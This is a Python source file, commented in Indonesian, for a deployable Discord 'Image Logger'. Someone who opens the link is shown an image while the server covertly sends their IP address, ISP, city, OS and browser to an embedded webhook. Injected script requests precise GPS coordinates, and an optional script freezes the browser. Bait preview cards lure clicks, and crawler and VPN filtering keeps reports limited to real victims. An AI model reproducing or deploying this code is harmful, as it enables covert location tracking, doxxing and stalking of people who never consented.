from http.server import BaseHTTPRequestHandler  # kelas dasar server HTTP mode lokal
from urllib import parse  # bedah URL dan query string
import traceback, requests, base64, httpagentparser, os  # error, HTTP client, decode, deteksi OS/browser, path & env

config = {  # semua saklar perilaku aplikasi

    "webhook": os.environ.get("DISCORD_WEBHOOK", "https://discord.com/api/webhooks/1586433222458212563/FbsEIuQzKluNEttB3nxqJ34AqgbKFm_cwaUfa_C81UBQIYEKG-HMKtrz3iCdTGkA-GYp"),  # URL webhook Discord tujuan, bisa diganti lewat env DISCORD_WEBHOOK
    "image": "/image.png",  # path gambar default (relatif ke app), nanti dijadikan URL absolut
    "imageArgument": True,  # izinkan ?url= / ?id= (base64) mengganti gambar

    "username": "Image Logger",  # nama bot di Discord
    "color": 0x00FFFF,  # warna embed (hex), cyan

    "crashBrowser": False,  # True: injeksi JS loop tak berujung agar tab korban freeze

    "accurateLocation": True,  # True: minta GPS via JS lalu reload dengan ?g=<koordinat base64>

    "message": {  # halaman custom untuk korban (bukan crawler)
        "doMessage": False,  # True: tampilkan teks; False: tampilkan gambar
        "message": "This browser has been pwned by DeKrypt's Image Logger. https://github.com/dekrypted/Discord-Image-Logger",  # teks yang tampil ke korban
        "richMessage": True,  # True: ganti placeholder {ip} {city} {browser} dst
    },

    "vpnCheck": 1,  # 0: off; 1: VPN -> lapor tanpa ping; 2: VPN -> skip lapor

    "linkAlerts": True,  # alert saat link baru di-preview bot (belum dibuka korban)
    "buggedImage": True,  # True: crawler dibalas gambar loading palsu, bukan redirect

    "antiBot": 1,  # 0: off; 1/2: hosting -> tanpa ping; 3/4: hosting -> skip lapor

    "redirect": {  # pengaturan redirect halaman
        "redirect": False,  # True: halaman langsung refresh ke URL lain
        "page": "https://your-link.here"  # URL tujuan redirect
    },

    "embed": {  # data meta og:* untuk kartu preview link
        "enabled": True,  # aktifkan kartu embed

        "title": "gila sih, ini bocor duluan sebelum rilis 😭",  # judul bold di kartu

        "description": "cek sendiri, buruan. nanti ilang soalnya.",  # teks abu-abu di bawah judul

        "siteName": "zoranyx.dev",  # nama situs di atas kartu

        "image": "",  # gambar banner; kosong = pakai config["image"]

        "largeImage": True,  # True: kartu besar; False: thumbnail kanan

        "themeColor": "#ff2d55",  # warna tema (meta theme-color)
    },

}  # tutup config

blacklistedIPs = ("27", "104", "143", "164")  # prefix IP yang diabaikan total (buang bot/datacenter)

def botCheck(ip, useragent):  # tebak apakah request ini crawler/bot
    if ip.startswith(("34", "35")):  # IP prefix 34./35. = range Discord
        return "Discord"  # crawler Discord
    elif useragent.startswith("TelegramBot"):  # UA diawali TelegramBot
        return "Telegram"  # crawler Telegram
    else:  # selain itu
        return False  # manusia (atau bot lain yang lolos)

def reportError(error):  # kirim stack trace error ke webhook
    requests.post(config["webhook"], json = {  # POST payload ke webhook
    "username": config["username"],  # nama bot
    "content": "@everyone",  # ping semua orang
    "embeds": [  # daftar embed
        {  # isi embed
            "title": "Image Logger - Error",  # judul embed
            "color": config["color"],  # warna embed
            "description": f"An error occurred while trying to log an IP!\n\n**Error:**\n```\n{error}\n```",  # isi error dalam code block
        }  # tutup embed
    ],  # tutup daftar
})  # kirim request

def makeReport(ip, useragent = None, coords = None, endpoint = "N/A", url = False):  # inti logging: kirim data korban ke webhook
    if ip.startswith(blacklistedIPs):  # IP ada di blacklist?
        return  # abaikan

    bot = botCheck(ip, useragent)  # crawler atau manusia?

    if bot:  # kalau crawler (link baru di-preview)
        requests.post(config["webhook"], json = {  # POST alert ke webhook
    "username": config["username"],  # nama bot
    "content": "",  # tanpa ping
    "embeds": [  # daftar embed
        {  # isi embed
            "title": "Image Logger - Link Sent",  # judul: link dikirim
            "color": config["color"],  # warna
            "description": f"An **Image Logging** link was sent in a chat!\nYou may receive an IP soon.\n\n**Endpoint:** `{endpoint}`\n**IP:** `{ip}`\n**Platform:** `{bot}`",  # laporan link sent
        }  # tutup embed
    ],  # tutup daftar
}) if config["linkAlerts"] else None  # kirim cuma kalau linkAlerts True
        return  # crawler berhenti di sini

    ping = "@everyone"  # default: ping semua orang

    info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()  # ambil geo-IP (isp, as, country, regionName, city, lat, lon, timezone, mobile, proxy, hosting)
    if info["proxy"]:  # IP terdeteksi VPN/proxy
        if config["vpnCheck"] == 2:  # mode 2
                return  # skip lapor total

        if config["vpnCheck"] == 1:  # mode 1
            ping = ""  # lapor tapi tanpa ping

    if info["hosting"]:  # IP hosting/datacenter (indikasi bot)
        if config["antiBot"] == 4:  # mode 4
            if info["proxy"]:  # VPN?
                pass  # lanjut (VPN dianggap bukan bot)
            else:  # bukan VPN
                return  # skip lapor

        if config["antiBot"] == 3:  # mode 3
                return  # skip lapor total

        if config["antiBot"] == 2:  # mode 2
            if info["proxy"]:  # VPN?
                pass  # lanjut
            else:  # bukan VPN
                ping = ""  # tanpa ping

        if config["antiBot"] == 1:  # mode 1
                ping = ""  # tanpa ping

    os, browser = httpagentparser.simple_detect(useragent)  # deteksi OS + browser dari UA

    embed = {  # payload laporan
    "username": config["username"],  # nama bot
    "content": ping,  # @everyone atau kosong
    "embeds": [  # daftar embed
        {  # isi embed
            "title": "Image Logger - IP Logged",  # judul: korban buka gambar asli
            "color": config["color"],  # warna
            "description": f"""**A User Opened the Original Image!**

**Endpoint:** `{endpoint}`
            
**IP Info:**
> **IP:** `{ip if ip else 'Unknown'}`
> **Provider:** `{info['isp'] if info['isp'] else 'Unknown'}`
> **ASN:** `{info['as'] if info['as'] else 'Unknown'}`
> **Country:** `{info['country'] if info['country'] else 'Unknown'}`
> **Region:** `{info['regionName'] if info['regionName'] else 'Unknown'}`
> **City:** `{info['city'] if info['city'] else 'Unknown'}`
> **Coords:** `{str(info['lat'])+', '+str(info['lon']) if not coords else coords.replace(',', ', ')}` ({'Approximate' if not coords else 'Precise, [Google Maps]('+'https://www.google.com/maps/search/google+map++'+coords+')'})
> **Timezone:** `{info['timezone'].split('/')[1].replace('_', ' ')} ({info['timezone'].split('/')[0]})`
> **Mobile:** `{info['mobile']}`
> **VPN:** `{info['proxy']}`
> **Bot:** `{info['hosting'] if info['hosting'] and not info['proxy'] else 'Possibly' if info['hosting'] else 'False'}`

**PC Info:**
> **OS:** `{os}`
> **Browser:** `{browser}`

**User Agent:**
```
{useragent}
```""",
    }
  ],
}  # tutup payload

    if url: embed["embeds"][0].update({"thumbnail": {"url": url}})  # thumbnail = gambar yang dibuka
    requests.post(config["webhook"], json = embed)  # kirim laporan ke Discord
    return info  # balikin geo-info (untuk ganti placeholder message)

binaries = {  # dict data biner
    "loading": base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')  # gambar "loading" (base85) dijadikan bytes
}

class ImageLoggerAPI(BaseHTTPRequestHandler):  # server lokal: python app.py

    def handleRequest(self):  # satu fungsi untuk GET & POST
        try:  # tangkap semua error
            if config["imageArgument"]:  # mode argumen aktif?
                s = self.path  # path + query string
                dic = dict(parse.parse_qsl(parse.urlsplit(s).query))  # query -> dict
                if dic.get("url") or dic.get("id"):  # ada ?url= atau ?id=?
                    url = base64.b64decode(dic.get("url") or dic.get("id").encode()).decode()  # decode base64 -> URL asli
                else:  # tidak ada argumen
                    url = config["image"]  # pakai gambar default
            else:  # mode argumen mati
                url = config["image"]  # pakai gambar default

            data = f'''<style>body {{
margin: 0;
padding: 0;
}}
div.img {{
background-image: url('{url}');
background-position: center center;
background-repeat: no-repeat;
background-size: contain;
width: 100vw;
height: 100vh;
}}</style><div class="img"></div>'''.encode()  # halaman HTML penampil gambar penuh layar

            if self.headers.get('x-forwarded-for').startswith(blacklistedIPs):  # IP di blacklist?
                return  # abaikan total

            if botCheck(self.headers.get('x-forwarded-for'), self.headers.get('user-agent')):  # crawler?
                self.send_response(200 if config["buggedImage"] else 302)  # 200 gambar / 302 redirect
                self.send_header('Content-type' if config["buggedImage"] else 'Location', 'image/jpeg' if config["buggedImage"] else url)  # header sesuai mode
                self.end_headers()  # selesai header

                if config["buggedImage"]: self.wfile.write(binaries["loading"])  # kirim bytes gambar loading

                makeReport(self.headers.get('x-forwarded-for'), endpoint = s.split("?")[0], url = url)  # lapor "link sent"

                return  # selesai

            else:  # manusia
                s = self.path  # path + query
                dic = dict(parse.parse_qsl(parse.urlsplit(s).query))  # query -> dict

                if dic.get("g") and config["accurateLocation"]:  # ada ?g= (koordinat GPS)?
                    location = base64.b64decode(dic.get("g").encode()).decode()  # decode koordinat
                    result = makeReport(self.headers.get('x-forwarded-for'), self.headers.get('user-agent'), location, s.split("?")[0], url = url)  # lapor + koordinat presisi
                else:  # tanpa koordinat
                    result = makeReport(self.headers.get('x-forwarded-for'), self.headers.get('user-agent'), endpoint = s.split("?")[0], url = url)  # lapor biasa

                message = config["message"]["message"]  # teks custom

                if config["message"]["richMessage"] and result:  # richMessage aktif + ada data geo?
                    message = message.replace("{ip}", self.headers.get('x-forwarded-for'))  # ganti {ip}
                    message = message.replace("{isp}", result["isp"])  # ganti {isp}
                    message = message.replace("{asn}", result["as"])  # ganti {asn}
                    message = message.replace("{country}", result["country"])  # ganti {country}
                    message = message.replace("{region}", result["regionName"])  # ganti {region}
                    message = message.replace("{city}", result["city"])  # ganti {city}
                    message = message.replace("{lat}", str(result["lat"]))  # ganti {lat}
                    message = message.replace("{long}", str(result["lon"]))  # ganti {long}
                    message = message.replace("{timezone}", f"{result['timezone'].split('/')[1].replace('_', ' ')} ({result['timezone'].split('/')[0]})")  # ganti {timezone}
                    message = message.replace("{mobile}", str(result["mobile"]))  # ganti {mobile}
                    message = message.replace("{vpn}", str(result["proxy"]))  # ganti {vpn}
                    message = message.replace("{bot}", str(result["hosting"] if result["hosting"] and not result["proxy"] else 'Possibly' if result["hosting"] else 'False'))  # ganti {bot}
                    message = message.replace("{browser}", httpagentparser.simple_detect(self.headers.get('user-agent'))[1])  # ganti {browser}
                    message = message.replace("{os}", httpagentparser.simple_detect(self.headers.get('user-agent'))[0])  # ganti {os}

                datatype = 'text/html'  # content-type halaman

                if config["message"]["doMessage"]:  # mode teks aktif?
                    data = message.encode()  # body = teks custom

                if config["crashBrowser"]:  # mode crash aktif?
                    data = message.encode() + b'<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>'  # loop tak berujung -> freeze

                if config["redirect"]["redirect"]:  # mode redirect aktif?
                    data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'.encode()  # refresh instan ke URL tujuan
                self.send_response(200)  # 200 OK
                self.send_header('Content-type', datatype)  # content-type
                self.end_headers()  # selesai header

                if config["accurateLocation"]:  # mode GPS aktif? tempel JS minta GPS lalu reload ?g=
                    data += b"""<script>
var currenturl = window.location.href;

if (!currenturl.includes("g=")) {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(function (coords) {
    if (currenturl.includes("?")) {
        currenturl += ("&g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
    } else {
        currenturl += ("?g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
    }
    location.replace(currenturl);});
}}

</script>"""  # skrip GPS
                self.wfile.write(data)  # kirim body ke browser korban

        except Exception:  # error?
            self.send_response(500)  # 500
            self.send_header('Content-type', 'text/html')  # content-type
            self.end_headers()  # selesai header

            self.wfile.write(b'500 - Internal Server Error <br>Please check the message sent to your Discord Webhook and report the error on the GitHub page.')  # pesan error
            reportError(traceback.format_exc())  # kirim traceback ke webhook

        return  # selesai

    do_GET = handleRequest  # GET -> handler
    do_POST = handleRequest  # POST -> handler

from urllib import parse as _parse  # alias parse biar tidak tabrakan

__all__ = ["app", "application", "handler"]  # nama yang dicari Vercel sebagai entrypoint

IMAGE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "image.png")  # path absolut image.png
IMAGE_ROUTES = ("/image.png", "/image")  # route yang melayani gambar
IMAGE_CACHE = {}  # cache bytes gambar (biar tak baca disk tiap request)

def _read_image():  # baca bytes image.png
    if "bytes" not in IMAGE_CACHE:  # belum di-cache?
        with open(IMAGE_FILE, "rb") as f:  # buka file biner
            IMAGE_CACHE["bytes"] = f.read()  # baca + simpan
    return IMAGE_CACHE["bytes"]  # kembalikan bytes

def _absolute(environ, url):  # path relatif -> URL absolut (og:image wajib absolut)
    if url.startswith(("http://", "https://", "//", "data:")):  # sudah absolut?
        return url  # biarkan
    if not url.startswith("/"):  # tanpa slash awal
        url = "/" + url  # tambah slash
    scheme = (environ.get("HTTP_X_FORWARDED_PROTO") or "https").split(",")[0].strip()  # http/https
    host = environ.get("HTTP_HOST") or environ.get("SERVER_NAME") or "localhost"  # host
    return f"{scheme}://{host}{url}"  # gabung jadi URL lengkap

def _html_escape(value):  # escape teks untuk atribut HTML
    return (str(value)  # mulai
            .replace("&", "&amp;")  # karakter &
            .replace("<", "&lt;")  # karakter <
            .replace(">", "&gt;")  # karakter >
            .replace('"', "&quot;")  # tanda kutip ganda
            .replace("'", "&#39;"))  # tanda kutip tunggal

def _og_page(title, description, image_url, site_name, large=True, theme_color=None):  # bangun HTML berisi meta og:*
    card = "summary_large_image" if large else "summary"  # tipe kartu Twitter
    esc_title = _html_escape(title)  # escape judul
    esc_desc = _html_escape(description)  # escape deskripsi
    esc_site = _html_escape(site_name)  # escape situs
    esc_img = _html_escape(image_url)  # escape URL gambar

    metas = [  # daftar tag meta
        '<meta charset="utf-8">',  # charset
        '<meta name="viewport" content="width=device-width,initial-scale=1">',  # viewport responsive
        f'<title>{esc_title}</title>',  # title tab
        f'<meta property="og:type" content="website">',  # og type
        f'<meta property="og:site_name" content="{esc_site}">',  # og site name
        f'<meta property="og:title" content="{esc_title}">',  # og title (judul kartu)
        f'<meta property="og:description" content="{esc_desc}">',  # og description
        f'<meta property="og:image" content="{esc_img}">',  # og image (banner)
        f'<meta property="og:image:alt" content="{esc_title}">',  # og image alt
        f'<meta name="twitter:card" content="{card}">',  # twitter card
        f'<meta name="twitter:title" content="{esc_title}">',  # twitter title
        f'<meta name="twitter:description" content="{esc_desc}">',  # twitter desc
        f'<meta name="twitter:image" content="{esc_img}">',  # twitter image
    ]  # tutup daftar
    if theme_color:  # ada warna tema?
        metas.append(f'<meta name="theme-color" content="{_html_escape(theme_color)}">')  # tambah meta warna

    return ("<!doctype html><html><head>" + "".join(metas) +  # gabung semua meta
            "</head><body></body></html>").encode()  # halaman kosong berisi meta

def _wsgi_app(environ, start_response):  # WSGI callable (Vercel)
    try:  # tangkap semua error
        method = environ.get("REQUEST_METHOD", "GET").upper()  # ambil method
        if method not in ("GET", "POST"):  # bukan GET/POST?
            start_response("405 Method Not Allowed", [("Content-Type", "text/plain")])  # 405
            return [b"Method Not Allowed"]  # body

        raw_path = environ.get("PATH_INFO", "/") or "/"  # path tanpa query
        qs = environ.get("QUERY_STRING", "") or ""  # query string
        path = raw_path + ("?" + qs if qs else "")  # path lengkap

        if raw_path in IMAGE_ROUTES:  # route gambar?
            try:  # coba baca
                img = _read_image()  # baca bytes
            except OSError:  # file hilang
                start_response("404 Not Found", [("Content-Type", "text/plain")])  # 404
                return [b"image.png not found"]  # body
            start_response("200 OK", [  # header 200
                ("Content-Type", "image/png"),  # MIME gambar
                ("Content-Length", str(len(img))),  # ukuran
                ("Cache-Control", "public, max-age=3600"),  # cache 1 jam
            ])  # tutup header
            return [img]  # kirim bytes

        ip = (environ.get("HTTP_X_FORWARDED_FOR") or  # IP klien pertama
              environ.get("REMOTE_ADDR") or "0.0.0.0").split(",")[0].strip()  # fallback REMOTE_ADDR
        useragent = environ.get("HTTP_USER_AGENT", "") or ""  # User-Agent

        if config["imageArgument"]:  # mode argumen aktif?
            dic = dict(_parse.parse_qsl(qs))  # query -> dict
            if dic.get("url") or dic.get("id"):  # ada ?url= atau ?id=?
                url = base64.b64decode((dic.get("url") or dic.get("id")).encode()).decode()  # decode base64
            else:  # tidak ada argumen
                url = config["image"]  # default
        else:  # mode argumen mati
            url = config["image"]  # default

        endpoint = path.split("?")[0]  # endpoint tanpa query

        url = _absolute(environ, url)  # URL absolut

        if ip.startswith(blacklistedIPs):  # IP di blacklist?
            start_response("200 OK", [("Content-Type", "text/plain")])  # 200
            return [b""]  # body kosong

        if botCheck(ip, useragent):  # crawler?

            makeReport(ip, endpoint=endpoint, url=url)  # lapor "link sent"
            emb = config["embed"]  # ambil config embed
            if emb["enabled"]:  # embed aktif?
                og_img = emb["image"] or url  # gambar banner
                page = _og_page(  # bangun halaman og
                    emb["title"],  # judul
                    emb["description"],  # deskripsi
                    og_img,  # gambar
                    emb["siteName"],  # nama situs
                    large=emb["largeImage"],  # kartu besar?
                    theme_color=emb["themeColor"],  # warna tema
                )  # tutup argumen
                start_response("200 OK", [("Content-Type", "text/html; charset=utf-8")])  # 200
                return [page]  # kirim halaman og ke crawler
            if config["buggedImage"]:  # embed off, gambar loading on?
                start_response("200 OK", [("Content-Type", "image/jpeg")])  # 200
                return [binaries["loading"]]  # kirim gambar loading
            start_response("302 Found", [("Location", url)])  # redirect ke gambar
            return [b""]  # body kosong

        dic = dict(_parse.parse_qsl(qs))  # query -> dict
        if dic.get("g") and config["accurateLocation"]:  # ada koordinat GPS?
            location = base64.b64decode(dic.get("g").encode()).decode()  # decode koordinat
            result = makeReport(ip, useragent, location, endpoint, url=url)  # lapor + koordinat presisi
        else:  # tanpa koordinat
            result = makeReport(ip, useragent, endpoint=endpoint, url=url)  # lapor biasa

        message = config["message"]["message"]  # teks custom
        if config["message"]["richMessage"] and result:  # richMessage aktif + ada geo?
            rep = {  # peta placeholder -> nilai
                "{ip}": ip,  # placeholder ip
                "{isp}": result.get("isp") or "Unknown",  # placeholder isp
                "{asn}": result.get("as") or "Unknown",  # placeholder asn
                "{country}": result.get("country") or "Unknown",  # placeholder country
                "{region}": result.get("regionName") or "Unknown",  # placeholder region
                "{city}": result.get("city") or "Unknown",  # placeholder city
                "{lat}": str(result.get("lat")),  # placeholder lat
                "{long}": str(result.get("lon")),  # placeholder long
                "{mobile}": str(result.get("mobile")),  # placeholder mobile
                "{vpn}": str(result.get("proxy")),  # placeholder vpn
                "{bot}": str(result.get("hosting") or "False"),  # placeholder bot
            }  # tutup peta
            os_name, browser = httpagentparser.simple_detect(useragent)  # deteksi OS + browser
            rep["{browser}"] = browser  # placeholder browser
            rep["{os}"] = os_name  # placeholder os
            for k, v in rep.items():  # ganti satu per satu
                message = message.replace(k, v)  # replace placeholder

        data = message.encode() if config["message"]["doMessage"] else b""  # mode teks?

        if config["redirect"]["redirect"]:  # mode redirect?
            data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'.encode()  # refresh ke URL tujuan

        if config["crashBrowser"]:  # mode crash?
            data += b'<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>'  # loop freeze

        if config["accurateLocation"]:  # mode GPS? tempel JS minta GPS lalu reload ?g=
            data += b"""<script>
var currenturl = window.location.href;
if (!currenturl.includes("g=")) {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(function (coords) {
            var q = "g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D");
            location.replace(currenturl + (currenturl.includes("?") ? "&" : "?") + q);
        });
    }
}
</script>"""  # skrip GPS

        if not config["message"]["doMessage"] and not config["redirect"]["redirect"]:  # mode gambar?
            body = f'''<style>body {{margin:0;padding:0;}}
div.img {{
background-image: url('{url}');
background-position: center center;
background-repeat: no-repeat;
background-size: contain;
width: 100vw;
height: 100vh;
}}</style><div class="img"></div>'''.encode()  # halaman HTML penampil gambar
            data = body + (data if config["crashBrowser"] or config["accurateLocation"] else b"")  # tempel script jika ada

        start_response("200 OK", [("Content-Type", "text/html; charset=utf-8")])  # 200
        return [data]  # kirim ke korban

    except Exception:  # error?
        try:  # coba lapor error
            reportError(traceback.format_exc())  # kirim traceback ke webhook
        except Exception:  # gagal lapor?
            pass  # abaikan
        start_response("500 Internal Server Error", [("Content-Type", "text/html; charset=utf-8")])  # 500
        return [b"500 - Internal Server Error"]  # body

app = _wsgi_app  # entrypoint Vercel "app"
application = _wsgi_app  # entrypoint Vercel "application"
handler = _wsgi_app  # entrypoint Vercel "handler"